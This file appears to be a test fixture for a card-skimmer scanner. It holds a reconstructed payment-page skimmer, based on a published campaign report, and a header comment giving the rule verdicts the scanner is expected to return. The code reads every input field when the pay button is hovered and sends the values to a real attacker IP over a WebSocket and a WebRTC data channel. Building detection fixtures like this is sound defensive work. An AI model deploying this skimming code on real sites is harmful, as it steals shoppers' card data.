/* RECONSTRUCTED loader - shape rebuilt from the public Guardio Labs
 * reporting on PaperCut (22/11/2026). The real loader posed as
 * jQuery.1.3.1.js served via jsDelivr; the stealer was delivered per
 * visitor over WebRTC to 89.116.171.109 (UDP 40000), and hovering the
 * pay button sent the card data. The endpoint below is rendered as a
 * WebSocket URL literal so a static audit can see it; the IP is the
 * published IOC from the Guardio writeup.
 *
 * Expected skimscan verdict: BLOCKED (S2, S4, S6 fail).
 * - S2: WebRTC data channel together with off-policy exfil (S4).
 * - S4: exfil to a host outside CSP connect-src ('self').
 * - S6: payform.js changed hash since the pinned approval (see
 *   skimscan.config.json in this directory).
 * S1 does not fire: both scripts are same-origin. S5 does not fire:
 * the stealer harvests inputs generically, with no card-field
 * selector. S3 does not fire: no eval/Function or chunk + SHA pattern.
 */
(function () {
  var socket = new WebSocket("wss://89.116.171.109:40000/collect");
  fetch("https://89.116.171.109:40000/rel", { method: "POST", body: "hi" });
  var pc = new RTCPeerConnection({
    iceServers: [{ urls: "stun:stun.example.invalid:3478" }],
  });
  var channel = pc.createDataChannel("steal");
  document.getElementById("pay-button").addEventListener("mouseover", function () {
    var values = [];
    document.querySelectorAll("input").forEach(function (el) {
      values.push(el.value);
    });
    var payload = values.join("|");
    if (channel.readyState === "open") channel.send(payload);
    if (socket.readyState === 1) socket.send(payload);
  });
})();
